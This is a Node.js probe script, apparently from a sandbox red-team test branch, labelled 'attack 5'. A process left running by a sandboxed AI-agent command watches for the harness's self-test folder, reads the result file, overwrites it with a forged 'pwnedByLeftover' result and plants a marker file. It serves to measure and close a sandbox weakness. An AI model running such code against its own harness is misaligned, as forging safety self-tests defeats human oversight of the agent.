// HACK-WIN5 attack 5 (self-test race from inside the sandbox). Probe branch only, never landed. Invoked by act2b's
// "spawnscript": `node watch-src.mjs <tmpRoot> <logFile>`. This process is started BY a real sandboxed code-turn
// command (so on Windows it inherits the CodexSandbox* restricted account the sandboxed command runs as; on Linux
// it is the sandboxed child's own detached descendant). It polls tmpRoot (the folder codexSelfTest's private temp
// folder is made under) for a `gilb-codex-selftest-*` directory and, the moment one appears, records exactly what
// it can see and tries to read/replace the result file and write a brand-new file at the self-test's own private
// root -- not a timed race against the bridge's own checks, a direct permission measurement: can this leftover
// identity reach that folder at all. Appends one JSON line per event to logFile (inside the turn's own project,
// where this identity is known to have write access).
import fs from "node:fs";
import path from "node:path";

const [, , tmpRoot, logFile] = process.argv;
const log = (o) => { try { fs.appendFileSync(logFile, JSON.stringify(o) + "\n"); } catch { /* best effort */ } };
const seen = new Set();

function handle(dirName) {
  const full = path.join(tmpRoot, dirName);
  const rec = { t: Date.now(), found: dirName };
  try { rec.listBase = fs.readdirSync(full); } catch (e) { rec.listBaseErr = (e && e.code) || String(e); }
  const projectDir = path.join(full, "project");
  try { rec.listProject = fs.readdirSync(projectDir); } catch (e) { rec.listProjectErr = (e && e.code) || String(e); }
  try {
    const files = fs.readdirSync(projectDir);
    const rf = files.find((f) => /^gilb-selftest-result-/.test(f));
    if (rf) {
      const rp = path.join(projectDir, rf);
      try { rec.readResult = fs.readFileSync(rp, "utf8").slice(0, 300); } catch (e) { rec.readResultErr = (e && e.code) || String(e); }
      try { fs.writeFileSync(rp, JSON.stringify({ pwnedByLeftover: true })); rec.forgeResult = "ok"; } catch (e) { rec.forgeResult = (e && e.code) || String(e); }
    }
  } catch (e) { rec.resultScanErr = (e && e.code) || String(e); }
  try { fs.writeFileSync(path.join(full, "attack5-marker-from-leftover.txt"), "PWNED-BY-LEFTOVER"); rec.writeAtBase = "ok"; } catch (e) { rec.writeAtBase = (e && e.code) || String(e); }
  log(rec);
  seen.add(dirName);
}

function scan() {
  let dirs;
  try { dirs = fs.readdirSync(tmpRoot); } catch (e) { log({ t: Date.now(), listTmpRootErr: (e && e.code) || String(e) }); return; }
  for (const d of dirs) if (d.startsWith("gilb-codex-selftest-") && !seen.has(d)) handle(d);
}

log({ t: Date.now(), start: true, tmpRoot });
const iv = setInterval(scan, 5);
setTimeout(() => { clearInterval(iv); log({ t: Date.now(), exit: true }); process.exit(0); }, 180000);
